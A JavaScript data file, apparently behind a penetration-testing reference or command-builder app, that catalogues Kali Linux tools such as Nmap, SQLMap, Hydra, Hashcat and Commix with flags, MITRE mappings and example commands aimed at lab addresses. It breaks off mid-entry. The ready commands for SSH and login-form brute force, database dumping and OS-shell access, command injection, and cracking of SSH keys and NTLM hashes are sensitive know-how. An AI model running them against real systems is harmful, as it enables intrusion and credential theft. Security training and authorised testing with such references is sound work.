export const KALI_TOOLS = [
  // ================= 01. INFORMATION GATHERING =================
  {
    id: 'nmap',
    name: 'Nmap',
    category: 'information-gathering',
    package: 'nmap',
    tagline: 'Network Mapper — industry-standard port scanner & service detector',
    description:
      'Uses raw IP packets to determine available hosts, running services, OS versions, packet filters/firewalls, and NSE scriptable vulnerabilities across networks.',
    risk: 'medium',
    interface: 'CLI',
    mitre: 'T1046 — Network Service Discovery',
    syntax: 'nmap [Scan Type] [Options] <target>',
    flags: [
      { flag: '-sS', desc: 'TCP SYN stealth scan (requires root)' },
      { flag: '-sV', desc: 'Probe open ports to determine service/version info' },
      { flag: '-sC', desc: 'Run default NSE scripts (equivalent to --script=default)' },
      { flag: '-O', desc: 'Enable OS detection' },
      { flag: '-A', desc: 'Aggressive scan: OS, version, script scanning, traceroute' },
      { flag: '-p-', desc: 'Scan all 65,535 TCP ports' },
      { flag: '-T4', desc: 'Aggressive timing template for faster scans' },
      { flag: '-Pn', desc: 'Treat all hosts as online (skip host discovery)' },
      { flag: '-oA <base>', desc: 'Output in normal, XML, and grepable formats' },
    ],
    examples: [
      {
        title: 'Full TCP Service & Script Enumeration',
        cmd: 'sudo nmap -sS -sV -sC -p- -T4 -oA scan_full 10.10.14.55',
        note: 'Thorough initial enumeration for CTF or pentest engagements.',
      },
      {
        title: 'Top 100 UDP Ports Scan',
        cmd: 'sudo nmap -sU --top-ports 100 -T4 10.10.14.55',
        note: 'Identifies SNMP, DNS, TFTP, and NTP services.',
      },
      {
        title: 'Vulnerability NSE Scan',
        cmd: 'nmap -sV --script vuln 10.10.14.55',
        note: 'Runs NSE vulnerability detection scripts against open ports.',
      },
    ],
    builder: {
      baseCmd: 'nmap',
      sudo: true,
      targetLabel: 'Target IP / CIDR / Host',
      targetPlaceholder: '10.10.14.55',
      options: [
        {
          id: 'scanType',
          label: 'Scan Type',
          type: 'select',
          choices: [
            { label: 'SYN Stealth (-sS)', value: '-sS' },
            { label: 'TCP Connect (-sT)', value: '-sT' },
            { label: 'UDP Scan (-sU)', value: '-sU' },
            { label: 'Ping Sweep (-sn)', value: '-sn' },
          ],
          defaultValue: '-sS',
        },
        {
          id: 'timing',
          label: 'Timing',
          type: 'select',
          choices: [
            { label: 'T3 (Normal)', value: '-T3' },
            { label: 'T4 (Aggressive)', value: '-T4' },
            { label: 'T2 (Polite)', value: '-T2' },
            { label: 'T5 (Insane)', value: '-T5' },
          ],
          defaultValue: '-T4',
        },
        { id: 'sv', label: 'Service Version (-sV)', type: 'checkbox', flag: '-sV', defaultValue: true },
        { id: 'sc', label: 'Default Scripts (-sC)', type: 'checkbox', flag: '-sC', defaultValue: true },
        { id: 'os', label: 'OS Detection (-O)', type: 'checkbox', flag: '-O', defaultValue: false },
        { id: 'pn', label: 'Skip Ping (-Pn)', type: 'checkbox', flag: '-Pn', defaultValue: false },
        { id: 'allPorts', label: 'All 65535 Ports (-p-)', type: 'checkbox', flag: '-p-', defaultValue: false },
        { id: 'ports', label: 'Custom Ports (-p)', type: 'text', flagPrefix: '-p ', placeholder: '22,80,443,8080' },
        { id: 'output', label: 'Output File (-oN)', type: 'text', flagPrefix: '-oN ', placeholder: 'nmap_results.txt' },
      ],
    },
  },
  {
    id: 'masscan',
    name: 'Masscan',
    category: 'information-gathering',
    package: 'masscan',
    tagline: 'Ultra-fast asynchronous TCP port scanner',
    description:
      'Capable of scanning the entire Internet in minutes by transmitting up to 10 million packets per second using its own custom TCP/IP stack.',
    risk: 'high',
    interface: 'CLI',
    mitre: 'T1046 — Network Service Discovery',
    syntax: 'sudo masscan <target> -p<ports> --rate=<pps>',
    flags: [
      { flag: '-p <ports>', desc: 'Port range (e.g., -p0-65535 or -p80,443)' },
      { flag: '--rate <n>', desc: 'Packet transmission rate in packets/sec' },
      { flag: '--banners', desc: 'Grab service banners on open ports' },
      { flag: '-e <iface>', desc: 'Specify network interface (e.g., tun0)' },
    ],
    examples: [
      {
        title: 'Fast Full-Port Discovery on Subnet',
        cmd: 'sudo masscan 10.10.14.0/24 -p1-65535 --rate=5000 -e tun0',
        note: 'Follow up discovered ports with Nmap -sV for deep fingerprinting.',
      },
    ],
  },
  {
    id: 'amass',
    name: 'OWASP Amass',
    category: 'information-gathering',
    package: 'amass',
    tagline: 'In-depth attack surface mapping & external asset discovery',
    description:
      'Performs DNS enumeration, OSINT scraping, certificate transparency lookup, and ASN/CIDR mapping to build a complete subdomain graph.',
    risk: 'low',
    interface: 'CLI',
    mitre: 'T1590 — Gather Victim Network Information',
    syntax: 'amass enum [options] -d <domain>',
    flags: [
      { flag: 'enum', desc: 'Perform DNS enumeration and network mapping' },
      { flag: '-passive', desc: 'Passive OSINT only (no direct DNS traffic to target)' },
      { flag: '-active', desc: 'Enable active zone transfers and cert grabbing' },
      { flag: '-d <domain>', desc: 'Target domain' },
      { flag: '-o <file>', desc: 'Write discovered subdomains to file' },
    ],
    examples: [
      {
        title: 'Passive Subdomain Discovery',
        cmd: 'amass enum -passive -d targetcorp.com -o subdomains.txt',
        note: 'Zero packets sent directly to target infrastructure.',
      },
    ],
  },
  {
    id: 'subfinder',
    name: 'Subfinder',
    category: 'information-gathering',
    package: 'subfinder',
    tagline: 'Fast passive subdomain discovery tool',
    description:
      'ProjectDiscovery tool that queries dozens of passive online sources (crt.sh, Shodan, VirusTotal, Censys) to enumerate valid subdomains rapidly.',
    risk: 'low',
    interface: 'CLI',
    mitre: 'T1596 — Search Open Technical Databases',
    syntax: 'subfinder -d <domain> [options]',
    flags: [
      { flag: '-d <domain>', desc: 'Target domain to enumerate' },
      { flag: '-all', desc: 'Use all passive sources (slower, more complete)' },
      { flag: '-silent', desc: 'Print only discovered subdomains' },
      { flag: '-o <file>', desc: 'Output file path' },
    ],
    examples: [
      {
        title: 'Pipeline into HTTPX',
        cmd: 'subfinder -d example.com -silent | httpx -status-code -title',
        note: 'Quickly find live web hosts from passive subdomains.',
      },
    ],
  },
  {
    id: 'theharvester',
    name: 'theHarvester',
    category: 'information-gathering',
    package: 'theharvester',
    tagline: 'OSINT harvester for emails, subdomains, IPs, and employees',
    description:
      'Gathers open-source intelligence from search engines, PGP key servers, and threat feeds to map an organization’s external footprint.',
    risk: 'low',
    interface: 'CLI',
    mitre: 'T1589 — Gather Victim Identity Information',
    syntax: 'theHarvester -d <domain> -b <source>',
    flags: [
      { flag: '-d <domain>', desc: 'Company domain to search' },
      { flag: '-b <source>', desc: 'Data source (all, bing, crtsh, dnsdumpster, yahoo)' },
      { flag: '-l <limit>', desc: 'Limit number of results' },
      { flag: '-f <file>', desc: 'Save results to HTML and XML' },
    ],
    examples: [
      {
        title: 'Gather Emails & Hosts from All Sources',
        cmd: 'theHarvester -d acme.local -l 500 -b crtsh,bing,duckduckgo',
        note: 'Ideal for OSINT phase before phishing or credential testing.',
      },
    ],
  },
  {
    id: 'whatweb',
    name: 'WhatWeb',
    category: 'information-gathering',
    package: 'whatweb',
    tagline: 'Next-generation web technology & CMS fingerprinter',
    description:
      'Identifies CMS platforms, blogging engines, JS libraries, web servers, analytics IDs, and embedded frameworks via 1,800+ plugins.',
    risk: 'low',
    interface: 'CLI',
    mitre: 'T1592 — Gather Victim Host Information',
    syntax: 'whatweb [options] <url>',
    flags: [
      { flag: '-a <1-4>', desc: 'Aggression level (1=stealthy, 3=aggressive, 4=heavy)' },
      { flag: '-v', desc: 'Verbose output with plugin descriptions' },
      { flag: '--log-json=<file>', desc: 'Export structured JSON report' },
    ],
    examples: [
      {
        title: 'Fingerprint Target Web Stack',
        cmd: 'whatweb -a 3 -v http://10.10.14.55',
        note: 'Reveals Apache/Nginx versions, PHP, WordPress, and headers.',
      },
    ],
  },
  {
    id: 'recon-ng',
    name: 'Recon-ng',
    category: 'information-gathering',
    package: 'recon-ng',
    tagline: 'Modular web reconnaissance framework with SQLite workspaces',
    description:
      'Metasploit-style interactive OSINT framework with marketplace modules for contacts, hosts, credentials, and API integrations.',
    risk: 'low',
    interface: 'CLI',
    mitre: 'T1593 — Search Open Websites/Domains',
    syntax: 'recon-ng -w <workspace>',
    flags: [
      { flag: '-w <name>', desc: 'Load or create a workspace' },
      { flag: 'marketplace search', desc: 'Search available OSINT modules' },
      { flag: 'modules load <mod>', desc: 'Load a reconnaissance module' },
    ],
    examples: [
      {
        title: 'Initialize Engagement Workspace',
        cmd: 'recon-ng -w corp_audit',
        note: 'Use `marketplace install all` inside console to fetch modules.',
      },
    ],
  },
  {
    id: 'dnsenum',
    name: 'DNSenum',
    category: 'information-gathering',
    package: 'dnsenum',
    tagline: 'Multithreaded DNS enumeration & zone transfer tester',
    description:
      'Discovers NS, MX, A, and TXT records, attempts AXFR zone transfers, and brute-forces subdomains from wordlists.',
    risk: 'medium',
    interface: 'CLI',
    mitre: 'T1590.002 — DNS',
    syntax: 'dnsenum [options] <domain>',
    flags: [
      { flag: '--enum', desc: 'Shortcut for standard enumeration + brute-force' },
      { flag: '-f <wordlist>', desc: 'Subdomain wordlist path' },
      { flag: '--threads <n>', desc: 'Number of concurrent threads' },
    ],
    examples: [
      {
        title: 'Full DNS Audit',
        cmd: 'dnsenum --enum -f /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-5000.txt example.com',
        note: 'Checks for misconfigured AXFR zone transfers automatically.',
      },
    ],
  },

  // ================= 02. VULNERABILITY ANALYSIS =================
  {
    id: 'nikto',
    name: 'Nikto',
    category: 'vulnerability-analysis',
    package: 'nikto',
    tagline: 'Classic web server vulnerability & misconfiguration scanner',
    description:
      'Scans web servers for 6,700+ potentially dangerous files/CGIs, outdated server versions, insecure HTTP headers, and default credentials.',
    risk: 'high',
    interface: 'CLI',
    mitre: 'T1595.002 — Vulnerability Scanning',
    syntax: 'nikto -h <target_url> [options]',
    flags: [
      { flag: '-h <host>', desc: 'Target host IP or URL' },
      { flag: '-p <ports>', desc: 'Target port(s), default 80' },
      { flag: '-ssl', desc: 'Force SSL mode on port' },
      { flag: '-Tuning <x>', desc: 'Scan tuning (1=Files, 2=Misconfig, 4=XSS, 9=SQLi)' },
      { flag: '-o <file>', desc: 'Save output to file (-Format html/txt/json)' },
    ],
    examples: [
      {
        title: 'Standard HTTP Audit',
        cmd: 'nikto -h http://10.10.14.55 -o nikto_report.html -Format htm',
        note: 'Generates a clean HTML report of server misconfigurations.',
      },
    ],
    builder: {
      baseCmd: 'nikto',
      sudo: false,
      targetLabel: 'Target Host / URL',
      targetPlaceholder: 'http://10.10.14.55',
      targetFlag: '-h',
      options: [
        { id: 'ssl', label: 'Force SSL (-ssl)', type: 'checkbox', flag: '-ssl', defaultValue: false },
        { id: 'ports', label: 'Port (-p)', type: 'text', flagPrefix: '-p ', placeholder: '80,443' },
        { id: 'tuning', label: 'Tuning (-Tuning)', type: 'text', flagPrefix: '-Tuning ', placeholder: '123b' },
        { id: 'output', label: 'Output File (-o)', type: 'text', flagPrefix: '-o ', placeholder: 'nikto.txt' },
      ],
    },
  },
  {
    id: 'nuclei',
    name: 'Nuclei',
    category: 'vulnerability-analysis',
    package: 'nuclei',
    tagline: 'YAML-template-driven fast vulnerability scanner',
    description:
      'ProjectDiscovery scanner executing thousands of community-curated YAML templates for CVEs, exposed panels, misconfigurations, and secrets.',
    risk: 'high',
    interface: 'CLI',
    mitre: 'T1595.002 — Vulnerability Scanning',
    syntax: 'nuclei -u <url> [options]',
    flags: [
      { flag: '-u <url>', desc: 'Target URL or host' },
      { flag: '-l <file>', desc: 'List of target URLs' },
      { flag: '-severity <lvl>', desc: 'Filter templates: info,low,medium,high,critical' },
      { flag: '-t <templates>', desc: 'Specific template directory or file' },
      { flag: '-rl <rate>', desc: 'Rate limit requests per second' },
    ],
    examples: [
      {
        title: 'Scan for High & Critical CVEs',
        cmd: 'nuclei -u https://target.local -severity high,critical -rl 50',
        note: 'Rate-limited scan focusing on exploitable findings.',
      },
    ],
  },
  {
    id: 'searchsploit',
    name: 'SearchSploit',
    category: 'vulnerability-analysis',
    package: 'exploitdb',
    tagline: 'Offline CLI search for the Exploit Database (Exploit-DB)',
    description:
      'Queries the local Kali mirror of Exploit-DB for public exploits, shellcodes, and vulnerability papers matching a software version.',
    risk: 'low',
    interface: 'CLI',
    mitre: 'T1588.005 — Obtain Capabilities: Exploits',
    syntax: 'searchsploit [options] <term>',
    flags: [
      { flag: '-m <EDB-ID>', desc: 'Mirror (copy) exploit file to current directory' },
      { flag: '-x <EDB-ID>', desc: 'Examine exploit code in pager' },
      { flag: '--nmap <xml>', desc: 'Parse Nmap XML output and match exploits' },
      { flag: '-w', desc: 'Show Exploit-DB web URLs' },
    ],
    examples: [
      {
        title: 'Match Exploits from Nmap XML',
        cmd: 'searchsploit --nmap scan_full.xml',
        note: 'Automatically correlates discovered service versions with known exploits.',
      },
    ],
  },
  {
    id: 'lynis',
    name: 'Lynis',
    category: 'vulnerability-analysis',
    package: 'lynis',
    tagline: 'Unix/Linux host security auditing & hardening tool',
    description:
      'Performs deep local compliance, kernel, SSH, firewall, and file permission audits for Linux/macOS systems.',
    risk: 'low',
    interface: 'CLI',
    mitre: 'T1082 — System Information Discovery',
    syntax: 'sudo lynis audit system',
    flags: [
      { flag: 'audit system', desc: 'Run full local system security audit' },
      { flag: '--quick', desc: 'Do not wait for keypress between sections' },
      { flag: '--pentest', desc: 'Run non-privileged pentest mode' },
    ],
    examples: [
      {
        title: 'Automated Hardening Audit',
        cmd: 'sudo lynis audit system --quick',
        note: 'Outputs a hardening index score (0-100) and actionable warnings.',
      },
    ],
  },
  {
    id: 'openvas',
    name: 'OpenVAS (GVM)',
    category: 'vulnerability-analysis',
    package: 'gvm',
    tagline: 'Full-featured enterprise vulnerability management suite',
    description:
      'Greenbone Vulnerability Management feeds 100,000+ Network Vulnerability Tests (NVTs) with web UI dashboards and CVSS scoring.',
    risk: 'high',
    interface: 'Web UI',
    mitre: 'T1595.002 — Vulnerability Scanning',
    syntax: 'sudo gvm-start',
    flags: [
      { flag: 'gvm-setup', desc: 'Initial setup and NVT feed sync' },
      { flag: 'gvm-check-setup', desc: 'Verify GVM services & certificates' },
      { flag: 'gvm-start', desc: 'Start web UI on https://127.0.0.1:9392' },
    ],
    examples: [
      {
        title: 'Launch Greenbone Web Console',
        cmd: 'sudo gvm-start',
        note: 'Access dashboard at https://127.0.0.1:9392 after setup.',
      },
    ],
  },

  // ================= 03. WEB APPLICATIONS =================
  {
    id: 'burpsuite',
    name: 'Burp Suite',
    category: 'web-applications',
    package: 'burpsuite',
    tagline: 'Premier intercepting proxy & web security testing platform',
    description:
      'Intercepts, modifies, and replays HTTP/HTTPS traffic via Proxy, Repeater, Intruder, Decoder, and Comparer modules.',
    risk: 'medium',
    interface: 'GUI',
    mitre: 'T1190 — Exploit Public-Facing Application',
    syntax: 'burpsuite &',
    flags: [
      { flag: 'Proxy (127.0.0.1:8080)', desc: 'Intercept browser requests/responses' },
      { flag: 'Repeater (Ctrl+R)', desc: 'Manually tamper and resend HTTP requests' },
      { flag: 'Intruder (Ctrl+I)', desc: 'Automated fuzzing & parameter brute-forcing' },
    ],
    examples: [
      {
        title: 'Launch Burp Suite Community',
        cmd: 'burpsuite &',
        note: 'Export CA cert from http://burpsuite to intercept HTTPS in Firefox.',
      },
    ],
  },
  {
    id: 'gobuster',
    name: 'Gobuster',
    category: 'web-applications',
    package: 'gobuster',
    tagline: 'Fast Go-based URI, DNS, and VHost brute-forcer',
    description:
      'Enumerates hidden directories, files, extensions, subdomains, and virtual hosts against web servers using high-concurrency goroutines.',
    risk: 'medium',
    interface: 'CLI',
    mitre: 'T1083 — File and Directory Discovery',
    syntax: 'gobuster dir -u <url> -w <wordlist> [options]',
    flags: [
      { flag: 'dir', desc: 'Directory/file enumeration mode' },
      { flag: 'dns', desc: 'Subdomain brute-forcing mode' },
      { flag: 'vhost', desc: 'Virtual host discovery mode' },
      { flag: '-u <url>', desc: 'Target base URL' },
      { flag: '-w <path>', desc: 'Wordlist path' },
      { flag: '-x <ext>', desc: 'File extensions (e.g., php,html,txt,bak)' },
      { flag: '-t <n>', desc: 'Number of concurrent threads (default 10)' },
      { flag: '-k', desc: 'Skip TLS certificate verification' },
    ],
    examples: [
      {
        title: 'Directory & Extension Discovery',
        cmd: 'gobuster dir -u http://10.10.14.55 -w /usr/share/wordlists/dirb/common.txt -x php,txt,html -t 40',
        note: 'Finds hidden admin panels, backup files, and API endpoints.',
      },
    ],
    builder: {
      baseCmd: 'gobuster',
      sudo: false,
      targetLabel: 'Target URL',
      targetPlaceholder: 'http://10.10.14.55',
      targetFlag: '-u',
      options: [
        {
          id: 'mode',
          label: 'Mode',
          type: 'select',
          choices: [
            { label: 'Directory (dir)', value: 'dir' },
            { label: 'Virtual Host (vhost)', value: 'vhost' },
            { label: 'DNS Subdomains (dns)', value: 'dns' },
          ],
          defaultValue: 'dir',
        },
        {
          id: 'wordlist',
          label: 'Wordlist (-w)',
          type: 'select',
          choices: [
            { label: 'dirb/common.txt', value: '-w /usr/share/wordlists/dirb/common.txt' },
            { label: 'dirbuster/directory-list-2.3-medium.txt', value: '-w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt' },
            { label: 'seclists/raft-medium-directories.txt', value: '-w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt' },
          ],
          defaultValue: '-w /usr/share/wordlists/dirb/common.txt',
        },
        { id: 'ext', label: 'Extensions (-x)', type: 'text', flagPrefix: '-x ', placeholder: 'php,html,txt,bak' },
        { id: 'threads', label: 'Threads (-t)', type: 'text', flagPrefix: '-t ', placeholder: '40' },
        { id: 'insecure', label: 'Skip TLS Verify (-k)', type: 'checkbox', flag: '-k', defaultValue: false },
      ],
    },
  },
  {
    id: 'ffuf',
    name: 'ffuf (Fuzz Faster U Fool)',
    category: 'web-applications',
    package: 'ffuf',
    tagline: 'Blazing-fast web fuzzer for paths, parameters, and headers',
    description:
      'Flexible HTTP fuzzer supporting FUZZ keyword placement anywhere in URLs, headers, cookies, or POST bodies with smart auto-calibration.',
    risk: 'medium',
    interface: 'CLI',
    mitre: 'T1595.003 — Wordlist Scanning',
    syntax: 'ffuf -u http://target/FUZZ -w <wordlist> [options]',
    flags: [
      { flag: '-u <url>', desc: 'Target URL containing FUZZ keyword' },
      { flag: '-w <file>', desc: 'Wordlist file path' },
      { flag: '-mc <codes>', desc: 'Match HTTP status codes (e.g., 200,301,403)' },
      { flag: '-fc <codes>', desc: 'Filter out HTTP status codes' },
      { flag: '-fs <size>', desc: 'Filter out response size in bytes' },
      { flag: '-ac', desc: 'Automatically calibrate filtering options' },
    ],
    examples: [
      {
        title: 'Auto-Calibrated Parameter Fuzzing',
        cmd: 'ffuf -u "http://10.10.14.55/api?FUZZ=id" -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt -ac',
        note: 'Discovers hidden GET query parameters cleanly.',
      },
    ],
  },
  {
    id: 'wpscan',
    name: 'WPScan',
    category: 'web-applications',
    package: 'wpscan',
    tagline: 'Black-box WordPress vulnerability & user scanner',
    description:
      'Enumerates WordPress core versions, vulnerable plugins, themes, timthumbs, backups, and usernames, plus supports password brute-forcing.',
    risk: 'high',
    interface: 'CLI',
    mitre: 'T1190 — Exploit Public-Facing Application',
    syntax: 'wpscan --url <url> [options]',
    flags: [
      { flag: '--url <url>', desc: 'Target WordPress site URL' },
      { flag: '-e <items>', desc: 'Enumerate: vp (vuln plugins), vt (themes), u (users)' },
      { flag: '--api-token <tok>', desc: 'WPVulnDB API token for CVE matching' },
      { flag: '-P <wordlist>', desc: 'Password wordlist for brute-force' },
    ],
    examples: [
      {
        title: 'Enumerate Plugins, Themes & Users',
        cmd: 'wpscan --url http://10.10.14.55 -e vp,vt,u --random-user-agent',
        note: 'Always check discovered plugins against known RCE/SQLi CVEs.',
      },
    ],
  },
  {
    id: 'zaproxy',
    name: 'OWASP ZAP',
    category: 'web-applications',
    package: 'zaproxy',
    tagline: 'Open-source automated web app security scanner & proxy',
    description:
      'Full-featured DAST scanner with spidering, AJAX crawling, passive/active vulnerability scanning, and CI/CD headless automation.',
    risk: 'medium',
    interface: 'CLI / GUI',
    mitre: 'T1190 — Exploit Public-Facing Application',
    syntax: 'zaproxy [options]',
    flags: [
      { flag: '-cmd', desc: 'Run inline without GUI' },
      { flag: '-quickurl <url>', desc: 'Run automated quick scan on URL' },
      { flag: '-quickout <file>', desc: 'Save XML/HTML report' },
    ],
    examples: [
      {
        title: 'Headless Quick Scan',
        cmd: 'zaproxy -cmd -quickurl http://10.10.14.55 -quickout zap_report.html',
        note: 'Great for automated CI/CD DAST pipelines.',
      },
    ],
  },
  {
    id: 'commix',
    name: 'Commix',
    category: 'web-applications',
    package: 'commix',
    tagline: 'Automated OS command injection detector & exploiter',
    description:
      'Tests HTTP parameters, headers, and cookies for classic, blind, and time-based OS command injection flaws.',
    risk: 'critical',
    interface: 'CLI',
    mitre: 'T1059 — Command and Scripting Interpreter',
    syntax: 'commix --url="<url>" [options]',
    flags: [
      { flag: '--url=<url>', desc: 'Target URL' },
      { flag: '--data=<post>', desc: 'POST data string' },
      { flag: '--os-cmd=<cmd>', desc: 'Execute single OS command' },
      { flag: '--batch', desc: 'Non-interactive default answers' },
    ],
    examples: [
      {
        title: 'Test POST Form for Command Injection',
        cmd: 'commix --url="http://10.10.14.55/ping.php" --data="ip=127.0.0.1" --batch',
        note: 'Drops into an interactive pseudo-shell if injection succeeds.',
      },
    ],
  },

  // ================= 04. DATABASE ASSESSMENT =================
  {
    id: 'sqlmap',
    name: 'SQLMap',
    category: 'database-assessment',
    package: 'sqlmap',
    tagline: 'Automatic SQL injection & database takeover tool',
    description:
      'Detects and exploits SQLi (Boolean, Error, Union, Stacked, Time-based) across MySQL, PostgreSQL, MSSQL, Oracle, and SQLite, with OS shell support.',
    risk: 'critical',
    interface: 'CLI',
    mitre: 'T1190 — Exploit Public-Facing Application',
    syntax: 'sqlmap -u "<url>" [options]',
    flags: [
      { flag: '-u <url>', desc: 'Target URL with injectable parameter' },
      { flag: '-r <req.txt>', desc: 'Load raw HTTP request from Burp Suite file' },
      { flag: '--dbs', desc: 'Enumerate all database names' },
      { flag: '-D <db> --tables', desc: 'Enumerate tables in specified DB' },
      { flag: '--dump', desc: 'Dump table entries' },
      { flag: '--os-shell', desc: 'Attempt interactive OS shell via DB' },
      { flag: '--level=1-5 --risk=1-3', desc: 'Increase test depth and payload risk' },
      { flag: '--batch', desc: 'Never ask for user input, use defaults' },
    ],
    examples: [
      {
        title: 'Enumerate Databases from Raw Request',
        cmd: 'sqlmap -r login_req.txt --dbs --batch --level=3',
        note: 'Using -r from Burp avoids complex cookie/header escaping.',
      },
      {
        title: 'Dump Specific Table',
        cmd: 'sqlmap -u "http://10.10.14.55/item.php?id=4" -D webapp -T users --dump --batch',
        note: 'Extracts user records and automatically cracks simple hashes.',
      },
    ],
    builder: {
      baseCmd: 'sqlmap',
      sudo: false,
      targetLabel: 'Target URL',
      targetPlaceholder: '"http://10.10.14.55/page.php?id=1"',
      targetFlag: '-u',
      options: [
        { id: 'dbs', label: 'Enumerate DBs (--dbs)', type: 'checkbox', flag: '--dbs', defaultValue: true },
        { id: 'currentUser', label: 'Current DB User (--current-user)', type: 'checkbox', flag: '--current-user', defaultValue: false },
        { id: 'batch', label: 'Non-interactive (--batch)', type: 'checkbox', flag: '--batch', defaultValue: true },
        { id: 'randomAgent', label: 'Random User-Agent (--random-agent)', type: 'checkbox', flag: '--random-agent', defaultValue: true },
        {
          id: 'level',
          label: 'Level',
          type: 'select',
          choices: [
            { label: 'Level 1 (Default)', value: '--level=1' },
            { label: 'Level 3 (Headers/Cookies)', value: '--level=3' },
            { label: 'Level 5 (Exhaustive)', value: '--level=5' },
          ],
          defaultValue: '--level=1',
        },
        { id: 'db', label: 'Database (-D)', type: 'text', flagPrefix: '-D ', placeholder: 'webapp' },
        { id: 'table', label: 'Table (-T)', type: 'text', flagPrefix: '-T ', placeholder: 'users' },
        { id: 'dump', label: 'Dump Table (--dump)', type: 'checkbox', flag: '--dump', defaultValue: false },
      ],
    },
  },
  {
    id: 'nosqlmap',
    name: 'NoSQLMap',
    category: 'database-assessment',
    package: 'nosqlmap',
    tagline: 'Automated MongoDB & NoSQL injection auditing tool',
    description:
      'Tests web apps and exposed NoSQL instances for JSON operator injection ($ne, $gt, $regex) and unauthenticated database access.',
    risk: 'high',
    interface: 'CLI',
    mitre: 'T1190 — Exploit Public-Facing Application',
    syntax: 'nosqlmap',
    flags: [
      { flag: 'Set Target Host/IP', desc: 'Configure target web app or MongoDB port 27017' },
      { flag: 'NoSQL Web App Attacks', desc: 'Fuzz POST/GET parameters for $ne bypass' },
    ],
    examples: [
      {
        title: 'Launch Interactive NoSQLMap Console',
        cmd: 'python3 nosqlmap.py',
        note: 'Tests MongoDB authentication bypasses and operator injection.',
      },
    ],
  },

  // ================= 05. PASSWORD ATTACKS =================
  {
    id: 'hydra',
    name: 'THC-Hydra',
    category: 'password-attacks',
    package: 'hydra',
    tagline: 'Parallelized online network login brute-forcer',
    description:
      'Supports 50+ protocols including SSH, FTP, RDP, SMB, HTTP-POST-FORM, MySQL, and SMTP for rapid credential spraying and brute-forcing.',
    risk: 'high',
    interface: 'CLI',
    mitre: 'T1110.001 — Brute Force: Password Guessing',
    syntax: 'hydra -l <user> -P <passlist> <target> <service>',
    flags: [
      { flag: '-l <user> / -L <file>', desc: 'Single username or username list' },
      { flag: '-p <pass> / -P <file>', desc: 'Single password or password list' },
      { flag: '-t <tasks>', desc: 'Parallel connections per target (default 16)' },
      { flag: '-f', desc: 'Exit on first valid credential pair found' },
      { flag: '-s <port>', desc: 'Use non-default service port' },
      { flag: '-V', desc: 'Verbose: show each login/pass attempt' },
    ],
    examples: [
      {
        title: 'SSH Brute-Force with RockYou',
        cmd: 'hydra -l admin -P /usr/share/wordlists/rockyou.txt ssh://10.10.14.55 -t 8 -f',
        note: 'Keep threads <= 8 on SSH to avoid rate-limiting or dropped sockets.',
      },
      {
        title: 'HTTP POST Form Attack',
        cmd: 'hydra -l admin -P rockyou.txt 10.10.14.55 http-post-form "/login:user=^USER^&pass=^PASS^:F=Invalid"',
        note: 'F=Invalid tells Hydra which response string indicates failure.',
      },
    ],
    builder: {
      baseCmd: 'hydra',
      sudo: false,
      targetLabel: 'Target IP / Host',
      targetPlaceholder: '10.10.14.55',
      options: [
        {
          id: 'service',
          label: 'Protocol',
          type: 'select',
          choices: [
            { label: 'SSH', value: 'ssh' },
            { label: 'FTP', value: 'ftp' },
            { label: 'SMB', value: 'smb' },
            { label: 'RDP', value: 'rdp' },
            { label: 'MySQL', value: 'mysql' },
          ],
          defaultValue: 'ssh',
        },
        { id: 'user', label: 'Username (-l)', type: 'text', flagPrefix: '-l ', placeholder: 'admin' },
        {
          id: 'passlist',
          label: 'Wordlist (-P)',
          type: 'select',
          choices: [
            { label: 'rockyou.txt', value: '-P /usr/share/wordlists/rockyou.txt' },
            { label: 'fasttrack.txt', value: '-P /usr/share/wordlists/fasttrack.txt' },
            { label: '10k-most-common.txt', value: '-P /usr/share/seclists/Passwords/Common-Credentials/10k-most-common.txt' },
          ],
          defaultValue: '-P /usr/share/wordlists/rockyou.txt',
        },
        { id: 'threads', label: 'Threads (-t)', type: 'text', flagPrefix: '-t ', placeholder: '8' },
        { id: 'stopFirst', label: 'Stop on First Match (-f)', type: 'checkbox', flag: '-f', defaultValue: true },
        { id: 'verbose', label: 'Verbose (-V)', type: 'checkbox', flag: '-V', defaultValue: false },
      ],
    },
  },
  {
    id: 'john',
    name: 'John the Ripper',
    category: 'password-attacks',
    package: 'john',
    tagline: 'Versatile offline CPU password hash cracker',
    description:
      'Auto-detects hundreds of hash formats and includes *2john utilities (zip2john, ssh2john, rar2john) for extracting crackable hashes from files.',
    risk: 'medium',
    interface: 'CLI',
    mitre: 'T1110.002 — Password Cracking',
    syntax: 'john --wordlist=<file> <hashfile>',
    flags: [
      { flag: '--wordlist=<path>', desc: 'Dictionary attack wordlist' },
      { flag: '--format=<fmt>', desc: 'Force hash format (e.g., raw-md5, bcrypt, nt)' },
      { flag: '--rules', desc: 'Enable word mangling rules' },
      { flag: '--show', desc: 'Display cracked passwords from potfile' },
    ],
    examples: [
      {
        title: 'Crack Protected SSH Private Key',
        cmd: 'ssh2john id_rsa > id_rsa.hash && john --wordlist=/usr/share/wordlists/rockyou.txt id_rsa.hash',
        note: 'Convert key with ssh2john first, then crack passphrase.',
      },
    ],
  },
  {
    id: 'hashcat',
    name: 'Hashcat',
    category: 'password-attacks',
    package: 'hashcat',
    tagline: 'World’s fastest GPU-accelerated password recovery tool',
    description:
      'Supports 300+ hash types using OpenCL/CUDA GPUs with dictionary, mask, combinator, and rule-based attacks.',
    risk: 'medium',
    interface: 'CLI',
    mitre: 'T1110.002 — Password Cracking',
    syntax: 'hashcat -m <mode> -a <attack_mode> <hashes> <wordlist>',
    flags: [
      { flag: '-m <id>', desc: 'Hash mode (0=MD5, 1000=NTLM, 1800=sha512crypt, 22000=WPA)' },
      { flag: '-a <0|1|3>', desc: '0=Straight, 1=Combinator, 3=Brute-force mask' },
      { flag: '-r <rule>', desc: 'Apply rule file (e.g., best64.rule)' },
      { flag: '--show', desc: 'Show cracked hashes' },
    ],
    examples: [
      {
        title: 'Crack NTLM Hashes with Best64 Rules',
        cmd: 'hashcat -m 1000 -a 0 ntlm.hashes /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule',
        note: 'Mode 1000 targets Windows NTLM hashes from SAM/NTDS dumps.',
      },
    ],
  },
  {
    id: 'cewl',
    name: 'CeWL',
    category: 'password-attacks',
    package: 'cewl',
    tagline: 'Custom wordlist generator by spidering target websites',
    description:
      'Crawls a target website to a specified depth and extracts unique words, company jargon, and metadata to build targeted password lists.',
